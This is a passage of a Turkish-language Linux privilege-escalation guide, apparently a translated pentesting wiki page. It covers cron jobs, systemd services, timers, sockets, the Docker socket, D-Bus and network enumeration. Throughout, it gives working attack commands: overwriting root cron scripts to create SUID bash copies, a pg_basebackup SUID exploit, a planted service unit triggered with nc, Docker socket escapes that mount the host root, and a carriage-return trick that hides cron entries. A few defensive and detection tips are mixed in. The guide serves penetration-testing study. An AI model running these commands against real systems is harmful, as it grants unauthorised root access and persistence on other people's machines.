Girdi, dosya meta verilerinden veya kullanıcı tarafından yazılabilir bir konumdan okunan başka bir alandan da gelebilir. Örneğin, bir görüntünün `Producer` etiketini okuyup `[[ "$producer" -eq "expected" ]]` ile karşılaştıran ayrıcalıklı bir temizleme betiği, değişken tırnak içine alınmış olsa bile aritmetik karşılaştırma yapar. Zamanlanmış görevin hangi kimlikle çalıştığını, etiketi hangi dosyaların sağlayabileceğini, karşılaştırmadan önce yapılan dönüşümleri ve Bash'in tam davranışını izleyin. Metin etiketleri için dizge karşılaştırması kullanın; sayılar için aritmetik işlem yapmadan önce girdinin ondalık rakamlardan oluştuğunu doğrulayın. [Bash aritmetik kurallarına](https://www.gnu.org/software/bash/manual/html_node/Shell-Arithmetic.html) bakın.

- Yaygın güvenlik açığı bulunan örüntü:
  ```bash
  #!/bin/bash
  # Example: parse a log and "sum" a count field coming from the log
  while IFS=',' read -r ts user count rest; do
      # count is untrusted if the log is attacker-controlled
      (( total += count ))     # or: let "n=$count"
  done < /var/www/app/log/application.log
  ```

- Dizi alt indisi mekanizması için güvenli yerel davranış denemesi (ayrıcalıklı süreç veya dosya değişikliği olmadan):
  ```bash
  code='x[$(printf marker >&2)]'
  [[ 200 -eq "$code" ]]
  # Bash may print "marker" while evaluating the arithmetic operand.
  ```

Gerçekte zamanlanmış betiği ve açtığı tam girdi yolunu izleyin. Günlük dosyasının kendisi yazılabilir olmasa bile, yapışkan bit içermeyen üst dizinine yazma ve dizin içeriğini listeleme izinleri olan bir kullanıcı dizin girdisini değiştirebilir; `namei -l` bu izinleri ayırt etmeye yardımcı olur. Farklı bir yazılabilir günlük yolu, okunamayan bir zamanlayıcı veya bu alanı hiçbir zaman Bash aritmetiği olarak değerlendirmeyen bir ayrıştırıcı, bu yolu kanıtlamaz.

### <span class="translation-source-anchor" id="cron-script-overwriting-and-symlink"></span>Cron betiğinin üzerine yazılması ve sembolik bağlantı

Eğer root tarafından çalıştırılan bir **cron betiğini değiştirebiliyorsanız** , kolayca bir kabuk elde edebilirsiniz:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > </PATH/CRON/SCRIPT>
#Wait until it is executed
/tmp/bash -p
```

Root tarafından çalıştırılan betik, **tam erişiminiz olan bir dizini** kullanıyorsa, bu klasörü silip **başka bir klasöre sembolik bağlantı oluşturmak** ve orada sizin kontrol ettiğiniz bir betik sunmak işe yarayabilir.

```bash
ln -d -s </PATH/TO/POINT> </PATH/CREATE/FOLDER>
```

### <span class="translation-source-anchor" id="symlink-validation-and-safer-file-handling"></span>Sembolik bağlantı doğrulaması ve daha güvenli dosya işlemleri

Dosyaları yol üzerinden okuyan veya yazan ayrıcalıklı betikleri/programları incelerken bağlantıların nasıl ele alındığını doğrulayın:

- `stat()` sembolik bağlantıyı izler ve hedefin üst verilerini döndürür.
- `lstat()` bağlantının kendisine ait üst verileri döndürür.
- `readlink -f` ve `namei -l`, nihai hedefi çözümlemeye ve yolun her bileşeninin izinlerini göstermeye yardımcı olur.

```bash
readlink -f /path/to/link
namei -l /path/to/link
```

Savunmacılar/geliştiriciler için sembolik bağlantı hilelerine karşı daha güvenli yöntemler şunlardır:

- `O_EXCL` ile `O_CREAT`: yol zaten varsa işlem başarısız olur (saldırganın önceden oluşturduğu bağlantıların/dosyaların kullanımını engeller).
- `openat()`: güvenilir bir dizin dosya tanıtıcısına göre işlem yapar.
- `mkstemp()`: güvenli izinlerle geçici dosyaları atomik olarak oluşturur.

### <span class="translation-source-anchor" id="custom-signed-cron-binaries-with-writable-payloads"></span>Yazılabilir yükler içeren özel imzalı cron ikilileri
Root cron işi tarafından çalıştırılan ikili dosyanın kendisine yazabilen sıradan bir kullanıcı ayrıcalık sınırını aşabilir; ancak özel bir imza denetimi imzasız bir ikameyi reddedebilir. Belgelendirilmiş vakada root'a ait ELF dosyasının modu `0760` idi; bu, grubundaki bir üyenin dosyaya yazmasına, root sahibinin ise dosyayı çalıştırmasına olanak tanıyordu. Görülebilen bir işlem izlemesinde, iş ikili dosyayı çalıştırmadan önce `objcopy` komutunun `.text_sig` bölümünü çıkardığı görüldü; doğrulayıcı betiğin tamamı okunamıyordu.<sup>[[2]](#references)</sup>

Başarılı olan ikame, sızdırılmış özel imzalama anahtarı malzemesi kullanılarak bir ELF imzalayıcısıyla imzalanmıştı. [Biçim belgeleri](https://github.com/NUAA-WatchDog/linux-elf-binary-signer), yürütülebilir dosyanın `.text` bölümünden türetilen bir imza bölümünü açıklıyor. `.text_sig` bölümüne yalnızca bir sertifika ya da eşleşen bir dize eklemenin, görünmeyen doğrulayıcıyı geçmeye yettiği gösterilmemiştir. Yazılabilir imzalı bir ikili dosyanın istismar edilebilir olduğu sonucuna varmadan önce gerçek zamanlanmış yolu, etkin yazma erişimini, root tarafından çalıştırılmasını ve doğrulayıcı politikasını kontrol edin. Tek başına bir `.text_sig` bölümü, yalnızca inceleme için bir ipucudur.

### <span class="translation-source-anchor" id="frequent-cron-jobs"></span>Sık çalışan cron işleri

Her 1, 2 veya 5 dakikada bir çalıştırılan işlemleri bulmak için süreçleri izleyebilirsiniz. Belki bundan yararlanarak ayrıcalıklarınızı yükseltebilirsiniz.

**1 dakika boyunca her 0,1 saniyede bir izleme yapmak**, **en az çalıştırılan komutlara göre sıralamak** ve en çok çalıştırılan komutları silmek için şunu yapabilirsiniz:

```bash
for i in $(seq 1 610); do ps -e --format cmd >> /tmp/monprocs.tmp; sleep 0.1; done; sort /tmp/monprocs.tmp | uniq -c | grep -v "\[" | sed '/^.\{200\}./d' | sort | grep -E -v "\s*[6-9][0-9][0-9]|\s*[0-9][0-9][0-9][0-9]"; rm /tmp/monprocs.tmp;
```

Ayrıca [**pspy**](https://github.com/DominicBreuker/pspy/releases) **kullanabilirsiniz** (bu, başlayan her süreci izler ve listeler).

### <span class="translation-source-anchor" id="root-backups-that-preserve-attacker-set-mode-bits-pg_basebackup"></span>Saldırganın belirlediği kip bitlerini koruyan root yedeklemeleri (pg_basebackup)

Root sahipliğindeki bir cron, yazma izninizin olduğu bir veritabanı dizininde `pg_basebackup` (veya herhangi bir özyinelemeli kopyalama işlemi) çalıştırıyorsa, yedek çıktısına aynı kip bitleriyle **root:root** olarak yeniden kopyalanacak bir **SUID/SGID ikilisi** yerleştirebilirsiniz.<sup>[[26]](#references)</sup>

Tipik keşif akışı (düşük ayrıcalıklı bir DB kullanıcısı olarak):
- Her dakika `/usr/lib/postgresql/14/bin/pg_basebackup -h /var/run/postgresql -U postgres -D /opt/backups/current/` benzeri bir şey çağıran root cron'unu bulmak için `pspy` kullanın.
- Kaynak kümenin (ör. `/var/lib/postgresql/14/main`) sizin tarafınızdan yazılabilir olduğunu ve işten sonra hedefin (`/opt/backups/current`) root'a ait olduğunu doğrulayın.

Exploit:

```bash
# As the DB service user owning the cluster directory
cd /var/lib/postgresql/14/main
cp /bin/bash .
chmod 6777 bash

# Wait for the next root backup run (pg_basebackup preserves permissions)
ls -l /opt/backups/current/bash  # expect -rwsrwsrwx 1 root root ... bash
/opt/backups/current/bash -p    # root shell without dropping privileges
```

Bu, `pg_basebackup`'ın kümeyi kopyalarken dosya kip bitlerini koruması sayesinde çalışır; root tarafından çağrıldığında hedef dosyalar **root sahipliğini ve saldırganın seçtiği SUID/SGID bitlerini** devralır. İzinleri koruyup çalıştırılabilir bir konuma yazan benzer ayrıcalıklı yedekleme/kopyalama yordamları da savunmasızdır.

### <span class="translation-source-anchor" id="invisible-cron-jobs"></span>Görünmez cron işleri

Bir cron işi **yorumdan sonra satır başı karakteri** (yeni satır karakteri olmadan) eklenerek oluşturulabilir ve cron işi çalışır. Örnek (satır başı karakterine dikkat edin):

```bash
#This is a comment inside a cron config file\r* * * * * echo "Surprise!"
```

Bu tür gizli girdileri tespit etmek için cron dosyalarını kontrol karakterlerini gösteren araçlarla inceleyin:

```bash
cat -A /etc/crontab
cat -A /etc/cron.d/*
sed -n 'l' /etc/crontab /etc/cron.d/* 2>/dev/null
xxd /etc/crontab | head
```

## <span class="translation-source-anchor" id="services"></span>Hizmetler

### <span class="translation-source-anchor" id="writable-service-files"></span>Yazılabilir _.service_ dosyaları

Herhangi bir `.service` dosyasına yazıp yazamadığınızı kontrol edin; yazabiliyorsanız dosyayı **değiştirerek** , hizmet **başlatıldığında** **arka kapınızın** **çalıştırılmasını** sağlayabilirsiniz, **yeniden başlatıldığında** veya **durdurulduğunda** (makine yeniden başlatılana kadar beklemeniz gerekebilir).\
Örneğin, arka kapınızı **`ExecStart=/tmp/script.sh`** ile .service dosyasının içine ekleyin.

### <span class="translation-source-anchor" id="writable-service-binaries"></span>Yazılabilir hizmet ikilileri

Hizmetler tarafından çalıştırılan ikililer üzerinde **yazma izniniz** varsa, bunları arka kapılarla değiştirebileceğinizi ve hizmetler yeniden çalıştırıldığında arka kapıların da çalıştırılacağını unutmayın.

### <span class="translation-source-anchor" id="systemd-path---relative-paths"></span>systemd PATH - Göreli Yollar

**systemd** tarafından kullanılan PATH'i şu komutla görebilirsiniz:

```bash
systemctl show-environment
```

PATH'teki klasörlerden herhangi birine **yazabildiğinizi** görürseniz **ayrıcalıkları yükseltebilirsiniz**. Şunlar gibi hizmet yapılandırma dosyalarında kullanılan **göreli yolları** aramanız gerekir:

```bash
ExecStart=faraday-server
ExecStart=/bin/sh -ec 'ifup --allow=hotplug %I; ifquery --state %I'
ExecStop=/bin/sh "uptux-vuln-bin3 -stuff -hello"
```

Ardından, yazabildiğiniz systemd PATH klasöründe **göreli yol ikilisiyle aynı ada sahip** bir **çalıştırılabilir dosya** oluşturun; hizmetten savunmasız eylemi (**Başlat**, **Durdur**, **Yeniden yükle**) gerçekleştirmesi istendiğinde, **arka kapınız çalıştırılır** (ayrıcalıksız kullanıcılar genellikle hizmetleri başlatamaz/durduramaz; yine de `sudo -l` kullanıp kullanamayacağınızı kontrol edin).

**Hizmetler hakkında daha fazla bilgi için `man systemd.service` sayfasına bakın.**

## <span class="translation-source-anchor" id="timers"></span>**Zamanlayıcılar**

**Zamanlayıcılar** , adları `**.timer**` ile biten ve `**.service**` dosyalarını veya olayları denetleyen systemd birim dosyalarıdır. **Zamanlayıcılar** , takvim saatine dayalı ve monotonik zaman olayları için yerleşik desteğe sahip olduklarından cron'a alternatif olarak kullanılabilir ve eşzamansız çalıştırılabilir.

Tüm zamanlayıcıları şu komutla listeleyebilirsiniz:

```bash
systemctl list-timers --all
```

### <span class="translation-source-anchor" id="writable-timers"></span>Yazılabilir zamanlayıcılar

Bir zamanlayıcıyı değiştirebiliyorsanız, systemd.unit tarafından tanımlanan öğelerden birini (ör. bir `.service` veya `.target`) çalıştırmasını sağlayabilirsiniz.

```bash
Unit=backdoor.service
```

Belgelerde Unit'in ne olduğunu okuyabilirsiniz:

> Bu zamanlayıcının süresi dolduğunda etkinleştirilecek birim. Bağımsız değişken, soneki ".timer" olmayan bir birim adıdır. Belirtilmezse bu değer, soneki dışında zamanlayıcı birimiyle aynı ada sahip bir hizmet olarak varsayılan değerini alır. (Yukarıya bakın.) Etkinleştirilen birim adıyla zamanlayıcı biriminin adının, sonek dışında aynı olması önerilir.

Bu izni kötüye kullanmak için şunları yapmanız gerekir:

- **Yazılabilir bir ikili dosyayı çalıştıran** bir systemd birimi (ör. bir `.service`) bulun.
- **Göreli bir yolu çalıştıran** ve **systemd PATH** üzerinde **yazma izinlerine** sahip olduğunuz bir systemd birimi bulun (bu yürütülebilir dosyanın kimliğine bürünmek için).

**Zamanlayıcılar hakkında daha fazla bilgi için `man systemd.timer` komutuna bakın.**

### <span class="translation-source-anchor" id="enabling-timer"></span>**Zamanlayıcıyı etkinleştirme**

Bir zamanlayıcıyı etkinleştirmek için root izinlerine sahip olmanız ve şu komutu çalıştırmanız gerekir:

```bash
sudo systemctl enable backu2.timer
Created symlink /etc/systemd/system/multi-user.target.wants/backu2.timer → /lib/systemd/system/backu2.timer.
```

**timer** 'ın `/etc/systemd/system/<WantedBy_section>.wants/<name>.timer` üzerine sembolik bağlantı oluşturularak **etkinleştirildiğine** dikkat edin.

## <span class="translation-source-anchor" id="sockets"></span>Soketler

Unix Etki Alanı Soketleri (UDS), istemci-sunucu modellerinde aynı veya farklı makinelerde **süreçler arası iletişimi** mümkün kılar. Bilgisayarlar arası iletişim için standart Unix tanımlayıcı dosyalarını kullanır ve `.socket` dosyaları aracılığıyla kurulur.<sup>[[14]](#references)</sup>

Soketler, `.socket` dosyaları kullanılarak yapılandırılabilir.

**Soketler hakkında daha fazla bilgi için `man systemd.socket` komutuna bakın.** Bu dosyada çeşitli ilginç parametreler yapılandırılabilir:

- `ListenStream`, `ListenDatagram`, `ListenSequentialPacket`, `ListenFIFO`, `ListenSpecial`, `ListenNetlink`, `ListenMessageQueue`, `ListenUSBFunction`: Bu seçenekler farklıdır, ancak bir özet soketin **nerede dinleme yapacağını belirtmek** için kullanılır (AF_UNIX soket dosyasının yolu, dinlenecek IPv4/6 adresi ve/veya bağlantı noktası numarası vb.).
- `Accept`: Boole türünde bir bağımsız değişken alır. **true** ise her gelen bağlantı için bir **hizmet örneği başlatılır** ve bu örneğe yalnızca bağlantı soketi aktarılır. **false** ise dinleme soketlerinin tümü **başlatılan hizmet birimine aktarılır** ve tüm bağlantılar için yalnızca bir hizmet birimi başlatılır. Bu değer, tek bir hizmet biriminin gelen tüm trafiği koşulsuz olarak işlediği datagram soketleri ve FIFO'lar için yok sayılır. **Varsayılan değer false'tur**. Performans nedenleriyle, yeni arka plan programlarının yalnızca `Accept=no` ile uyumlu olacak şekilde yazılması önerilir.
- `ExecStartPre`, `ExecStartPost`: Bir veya daha fazla komut satırı alır; bunlar dinleme **soketleri**/FIFO'ları oluşturulup bağlanmadan **önce** veya bağlandıktan **sonra** **çalıştırılır** . Komut satırının ilk belirteci mutlak bir dosya adı olmalı, ardından süreç için bağımsız değişkenler gelmelidir.
- `ExecStopPre`, `ExecStopPost`: Dinleme yapan **yuvalar** kapatılmadan **önce yürütülen** veya kapatılıp **sonra yürütülen** ek **yuvalar**/FIFO'lar sırasıyla **kapatılır** ve kaldırılır.
- `Service`: Gelen **trafikte** etkinleştirilecek **hizmet** biriminin adını belirtir (**etkinleştirmek için** ). Bu ayara yalnızca Accept=no olan yuvalar için izin verilir. Varsayılan olarak yuvayla aynı adı taşıyan hizmet kullanılır (sonek değiştirilerek). Çoğu durumda bu seçeneğin kullanılması gerekmez.

### <span class="translation-source-anchor" id="writable-socket-files"></span>Yazılabilir .socket dosyaları

**Yazılabilir** bir `.socket` dosyası bulursanız, `[Socket]` bölümünün başına `ExecStartPre=/home/kali/sys/backdoor` gibi bir şey **ekleyebilirsiniz** ve arka kapı, yuva oluşturulmadan önce çalıştırılır. Bu nedenle, **muhtemelen makine yeniden başlatılana kadar beklemeniz gerekecek.**\
_Sistem bu yuva dosyası yapılandırmasını kullanıyor olmalıdır; aksi takdirde arka kapı çalıştırılmaz._

### <span class="translation-source-anchor" id="socket-activation--writable-unit-path-create-missing-service"></span>Yuva etkinleştirme + yazılabilir birim yolu (eksik hizmet oluşturma)

Bir diğer yüksek etkili yanlış yapılandırma şudur:

- `Accept=no` ayarına sahip bir yuva birimi ve `Service=<name>.service`
- başvurulan hizmet biriminin eksik olması
- bir saldırganın `/etc/systemd/system` dizinine (veya başka bir birim arama yoluna) yazabilmesi

Bu durumda saldırgan `<name>.service` oluşturabilir, ardından yuvaya trafik göndererek systemd'nin yeni hizmeti yükleyip root olarak çalıştırmasını sağlayabilir.

Hızlı akış:

```bash
systemctl cat vuln.socket
# [Socket]
# Accept=no
# Service=vuln.service
```

```bash
cat >/etc/systemd/system/vuln.service <<'EOF'
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash'
EOF
nc -q0 127.0.0.1 9999
/var/tmp/rootbash -p
```

### <span class="translation-source-anchor" id="writable-sockets"></span>Yazılabilir yuvalar

**Yazılabilir bir yuva tespit ederseniz** (_burada Unix yuvalarından söz ediyoruz, yapılandırma amaçlı `.socket` dosyalarından değil_), bu yuva ile **iletişim kurabilir** ve belki bir güvenlik açığından yararlanabilirsiniz.

### <span class="translation-source-anchor" id="enumerate-unix-sockets"></span>Unix yuvalarını listeleme

```bash
netstat -a -p --unix
```

### <span class="translation-source-anchor" id="raw-connection"></span>Ham bağlantı

```bash
#apt-get install netcat-openbsd
nc -U /tmp/socket  #Connect to UNIX-domain stream socket
nc -uU /tmp/socket #Connect to UNIX-domain datagram socket

#apt-get install socat
socat - UNIX-CLIENT:/dev/socket #connect to UNIX-domain socket, irrespective of its type
```

**İstismar örneği:**


{{#ref}}
../../network-information/socket-command-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="http-sockets"></span>HTTP yuvaları

HTTP isteklerini **dinleyen yuvalar** olabilir (_.socket dosyalarından değil, Unix yuvası görevi gören dosyalardan söz ediyorum_). Bunu şu komutla kontrol edebilirsiniz:

```bash
curl --max-time 2 --unix-socket /path/to/socket/file http://localhost/
```

Yuva bir HTTP isteğine **yanıt veriyorsa** , onunla **iletişim kurabilir** ve belki bir güvenlik açığından **yararlanabilirsiniz**.

### <span class="translation-source-anchor" id="writable-docker-socket"></span>Yazılabilir Docker yuvası

Genellikle `/var/run/docker.sock` konumunda bulunan Docker yuvası, güvenliği sağlanması gereken kritik bir dosyadır. Varsayılan olarak `root` kullanıcısı ve `docker` grubunun üyeleri yazma iznine sahiptir. Bu sokete yazma erişimine sahip olmak, ayrıcalık yükseltmeye yol açabilir. Bunun nasıl yapılabileceğini ve Docker CLI kullanılamıyorsa uygulanabilecek alternatif yöntemleri aşağıda açıklıyoruz.

#### <span class="translation-source-anchor" id="privilege-escalation-with-docker-cli"></span>**Docker CLI ile Ayrıcalık Yükseltme**

Docker soketine yazma erişiminiz varsa aşağıdaki komutları kullanarak ayrıcalıklarınızı yükseltebilirsiniz:<sup>[[15]](#references)</sup>

```bash
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu chroot /host /bin/bash
docker -H unix:///var/run/docker.sock run -it --privileged --pid=host debian nsenter -t 1 -m -u -n -i sh
```

Bu komutlar, ana makinenin dosya sistemine root düzeyinde erişimi olan bir kapsayıcı çalıştırmanızı sağlar.

#### <span class="translation-source-anchor" id="using-docker-api-directly"></span>**Docker API'sini Doğrudan Kullanma**

Docker CLI kullanılamadığı durumlarda, Unix soketi üzerinden ham HTTP kullanılarak Docker soketinden yine de kötüye yararlanılabilir. En güvenilir iş akışı şöyledir:

- ana makinenin kök dizini bağlama noktası olarak bağlanmış, uzun süre çalışan bir yardımcı kapsayıcı oluşturun
- kapsayıcıyı başlatın
- bu yardımcı kapsayıcının içinde bir `exec` örneği oluşturun
- `exec` örneğini başlatın ve çıktıyı API üzerinden okuyun

**Docker imajlarını listeleme**

```bash
curl --unix-socket /var/run/docker.sock http://localhost/images/json
```

**Yardımcı kapsayıcı oluşturma ve başlatma**

```bash
HELPER=helper

curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine:3.20","Cmd":["sleep","99999"],"HostConfig":{"Binds":["/:/host"]}}' \
  "http://localhost/v1.47/containers/create?name=${HELPER}"

curl --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/v1.47/containers/${HELPER}/start"
```

**Bir exec örneği oluşturma**

```bash
EXEC_ID=$(
  curl -s --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    -d '{"AttachStdout":true,"AttachStderr":true,"Tty":true,"Cmd":["sh","-lc","find /host/root -maxdepth 1 -type f"]}' \
    "http://localhost/v1.47/containers/${HELPER}/exec" \
  | tr -d '\n' \
  | sed -n 's/.*"Id":"\([^"]*\)".*/\1/p'
)
```

**Exec örneğini başlatma ve çıktıyı okuma**

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Detach":false,"Tty":true}' \
  "http://localhost/v1.47/exec/${EXEC_ID}/start"
```

Bu yöntem, `attach` komutunu `socat` veya `nc -U` ile elle kullanmaya çalışmaktan genellikle daha güvenilirdir. `/:/host` bağlamasıyla bir yardımcı kapsayıcı oluşturabildiğinizde, `exec` örneklerini kullanarak `/host/root/...` gibi dosyaları okuyabilir, `/host/root/.ssh` altına SSH anahtarları ekleyebilir veya ana makinenin başlangıç dosyalarını değiştirebilirsiniz.

### <span class="translation-source-anchor" id="others"></span>Diğerleri

Docker soketi üzerinde yazma izniniz **`docker` grubunda olmanızdan** kaynaklanıyorsa, [**ayrıcalık yükseltmek için daha fazla yolunuz**](../../user-information/interesting-groups-linux-pe/index.html#docker-group) olduğunu unutmayın. Eğer [**Docker API'si bir bağlantı noktasını dinliyorsa** onu da ele geçirebilirsiniz](../../../network-services-pentesting/2375-pentesting-docker.md#compromising).

Kapsayıcılardan kaçmanın veya ayrıcalık yükseltmek için kapsayıcı çalışma ortamlarından kötüye yararlanmanın **daha fazla yolunu** şurada bulabilirsiniz:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Containerd (ctr) ile ayrıcalık yükseltme

**`ctr` komutunu** kullanabildiğinizi fark ederseniz, **ayrıcalık yükseltmek için bu komuttan kötüye yararlanabileceğinizden** aşağıdaki sayfayı okuyun:


{{#ref}}
../../containers-namespaces/containerd-ctr-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="runc-privilege-escalation"></span>**RunC** ile ayrıcalık yükseltme

**`runc`** komutunu kullanabildiğinizi fark ederseniz, **ayrıcalıkları yükseltmek için bu komutu kötüye kullanabileceğinizden** aşağıdaki sayfayı okuyun:


{{#ref}}
../../containers-namespaces/runc-privilege-escalation.md
{{#endref}}

## **D-Bus**

D-Bus, uygulamaların verimli biçimde etkileşim kurmasını ve veri paylaşmasını sağlayan gelişmiş bir **İşlemler Arası İletişim (IPC) sistemidir** . Modern Linux sistemleri düşünülerek tasarlanan bu sistem, farklı uygulama iletişimi biçimleri için sağlam bir çerçeve sunar.<sup>[[16]](#references)</sup>

Sistem çok yönlüdür; **geliştirilmiş UNIX etki alanı soketlerini** andıran ve işlemler arasındaki veri alışverişini iyileştiren temel IPC'yi destekler. Ayrıca olayların veya sinyallerin yayınlanmasına yardımcı olarak sistem bileşenleri arasında sorunsuz tümleşmeyi destekler. Örneğin, gelen bir aramayla ilgili Bluetooth arka plan programından gelen bir sinyal, müzik çaların sesi kapatmasını sağlayarak kullanıcı deneyimini iyileştirebilir. Buna ek olarak D-Bus, uygulamalar arasında hizmet isteklerini ve yöntem çağrılarını basitleştiren bir uzak nesne sistemini destekleyerek geleneksel olarak karmaşık olan süreçleri kolaylaştırır.

D-Bus, ileti izinlerini (yöntem çağrıları, sinyal gönderimleri vb.) eşleşen politika kurallarının kümülatif etkisine göre yöneten bir **izin ver/engelle modeli** üzerinden çalışır. Bu politikalar veri yoluyla etkileşimleri belirler ve bu izinlerin kötüye kullanılması yoluyla ayrıcalık yükseltmeye olanak tanıyabilir.

`/etc/dbus-1/system.d/wpa_supplicant.conf` dosyasındaki böyle bir politikaya örnek verilmiştir. Bu örnek, root kullanıcısının `fi.w1.wpa_supplicant1` üzerinde sahiplik kurma, bu hedefe ileti gönderme ve bu hedeften ileti alma izinlerini ayrıntılarıyla açıklar.

Kullanıcı veya grup belirtilmeyen politikalar genel olarak uygulanırken, "default" bağlamındaki politikalar diğer belirli politikaların kapsamadığı her şeye uygulanır.

```xml
<policy user="root">
    <allow own="fi.w1.wpa_supplicant1"/>
    <allow send_destination="fi.w1.wpa_supplicant1"/>
    <allow send_interface="fi.w1.wpa_supplicant1"/>
    <allow receive_sender="fi.w1.wpa_supplicant1" receive_type="signal"/>
</policy>
```

**D-Bus iletişiminin nasıl numaralandırılacağını ve istismar edileceğini buradan öğrenin:**


{{#ref}}
../../processes-crontab-systemd-dbus/d-bus-enumeration-and-command-injection-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="network"></span>**Ağ**

Ağı numaralandırıp makinenin konumunu belirlemek her zaman ilgi çekicidir.

### <span class="translation-source-anchor" id="generic-enumeration"></span>Genel numaralandırma

```bash
#Hostname, hosts and DNS
cat /etc/hostname /etc/hosts /etc/resolv.conf
dnsdomainname

#NSS resolution order (hosts file vs DNS)
grep -E '^(hosts|networks):' /etc/nsswitch.conf
getent hosts localhost

#Content of /etc/inetd.conf & /etc/xinetd.conf
cat /etc/inetd.conf /etc/xinetd.conf

#Interfaces
cat /etc/networks
(ifconfig || ip a)
(ip -br addr || ip addr show)

#Routes and policy routing (pivot paths)
ip route
ip -6 route
ip rule
ip route get 1.1.1.1

#L2 neighbours
(arp -e || arp -a || ip neigh)

#Neighbours
(arp -e || arp -a)
(route || ip n)

#L2 topology (VLANs/bridges/bonds)
ip -d link
bridge link 2>/dev/null

#Network namespaces (hidden interfaces/routes in containers)
ip netns list 2>/dev/null
ls /var/run/netns/ 2>/dev/null
nsenter --net=/proc/1/ns/net ip a 2>/dev/null

#Iptables rules
(timeout 1 iptables -L 2>/dev/null; cat /etc/iptables/* | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null)

#nftables and firewall wrappers (modern hosts)
sudo nft list ruleset 2>/dev/null
sudo nft list ruleset -a 2>/dev/null
sudo ufw status verbose 2>/dev/null
sudo firewall-cmd --state 2>/dev/null
sudo firewall-cmd --list-all 2>/dev/null

#Forwarding / asymmetric routing / conntrack state
sysctl net.ipv4.ip_forward net.ipv6.conf.all.forwarding net.ipv4.conf.all.rp_filter 2>/dev/null
sudo conntrack -L 2>/dev/null | head -n 20

#Files used by network services
lsof -i
```

Etkin bir `/etc/inetd.conf` girdisi GNU Inetutils `telnetd`'yi root olarak çalıştırıyorsa, yapılandırılan ikili dosyanın sürümünü ve yerel dinleyiciyi, bağlantı noktası yalnızca geri döngü arayüzüne bağlı olsa bile kontrol edin. GNU Inetutils 1.9.3 ile 2.7 sürümleri arasında, istemcinin sağladığı `USER` değerinin `login -f` komutuna ulaştığı bir [Telnet kimlik doğrulama atlatma açığı](https://seclists.org/oss-sec/2026/q1/89) vardı (CVE-2026-24061). Bir işlem veya sürüm dizesi yalnızca bir göstergedir; sistemi açığa çıkmış olarak değerlendirmeden önce üreticinin yama durumunu ve gerçek arka plan programını doğrulayın. Daha fazla ayrıntı için [Telnet kılavuzuna](../../../network-services-pentesting/pentesting-telnet.md) bakın.

### <span class="translation-source-anchor" id="outbound-filtering-quick-triage"></span>Giden trafik filtrelemesinde hızlı ön değerlendirme

Ana makine komut çalıştırabiliyor ancak geri çağrılar başarısız oluyorsa DNS, taşıma, proxy ve yönlendirme filtrelemelerini hızla birbirinden ayırın:

```bash
# DNS over UDP and TCP (TCP fallback often survives UDP/53 filters)
dig +time=2 +tries=1 @1.1.1.1 google.com A
dig +tcp +time=2 +tries=1 @1.1.1.1 google.com A

# Common outbound ports
for p in 22 25 53 80 443 587 8080 8443; do nc -vz -w3 example.org "$p"; done

# Route/path clue for 443 filtering
sudo traceroute -T -p 443 example.org 2>/dev/null || true

# Proxy-enforced environments and remote-DNS SOCKS testing
env | grep -iE '^(http|https|ftp|all)_proxy|no_proxy'
curl --socks5-hostname <ip>:1080 https://ifconfig.me
```

### <span class="translation-source-anchor" id="open-ports"></span>Açık bağlantı noktaları

Makineye erişmeden önce etkileşim kuramadığınız, makinede çalışan ağ hizmetlerini her zaman kontrol edin:

```bash
(netstat -punta || ss --ntpu)
(netstat -punta || ss --ntpu) | grep "127.0"
ss -tulpn
#Quick view of local bind addresses (great for hidden/isolated interfaces)
ss -tulpn | awk '{print $5}' | sort -u
```

Dinleyicileri bağlanma hedeflerine göre sınıflandırın:

- `0.0.0.0` / `[::]`: tüm yerel arayüzlerde dışarıya açıktır.
- `127.0.0.1` / `::1`: yalnızca yerel erişim (tünel/iletme için uygun adaylar).
- Belirli dahili IP'ler (örn. `10.x`, `172.16/12`, `192.168.x`, `fe80::`): genellikle yalnızca dahili ağ segmentlerinden erişilebilir.

### <span class="translation-source-anchor" id="local-only-service-triage-workflow"></span>Yalnızca yerel hizmetleri inceleme iş akışı

Bir ana makineyi ele geçirdiğinizde, `127.0.0.1` adresine bağlı hizmetlere çoğu zaman ilk kez kabuğunuzdan erişebilirsiniz. Hızlı bir yerel iş akışı:

```bash
# 1) Find local listeners
ss -tulnp

# 2) Discover open localhost TCP ports
nmap -Pn --open -p- 127.0.0.1

# 3) Fingerprint only discovered ports
nmap -Pn -sV -p <ports> 127.0.0.1

# 4) Manually interact / banner grab
nc 127.0.0.1 <port>
printf 'HELP\r\n' | nc 127.0.0.1 <port>
```

### <span class="translation-source-anchor" id="linpeas-as-a-network-scanner-network-only-mode"></span>Ağ tarayıcısı olarak LinPEAS (yalnızca ağ modu)

Yerel PE denetimlerinin yanı sıra linPEAS, odaklanmış bir ağ tarayıcısı olarak çalışabilir. `$PATH` içindeki mevcut ikili dosyaları kullanır (genellikle `fping`, `ping`, `nc`, `ncat`) ve araç yüklemez.

```bash
# Auto-discover subnets + hosts + quick ports
./linpeas.sh -t

# Host discovery in CIDR
./linpeas.sh -d 10.10.10.0/24

# Host discovery + custom ports
./linpeas.sh -d 10.10.10.0/24 -p 22,80,443

# Scan one IP (default/common ports)
./linpeas.sh -i 10.10.10.20

# Scan one IP with selected ports
./linpeas.sh -i 10.10.10.20 -p 21,22,80,443
```

`-d`, `-p` veya `-i` seçeneklerinden birini `-t` olmadan verirseniz, linPEAS yalnızca ağ tarayıcısı olarak çalışır (diğer ayrıcalık yükseltme denetimlerini atlar).

### <span class="translation-source-anchor" id="sniffing"></span>Ağ trafiğini dinleme

Trafiği dinleyip dinleyemediğinizi kontrol edin. Dinleyebiliyorsanız bazı kimlik bilgilerini ele geçirebilirsiniz.

```
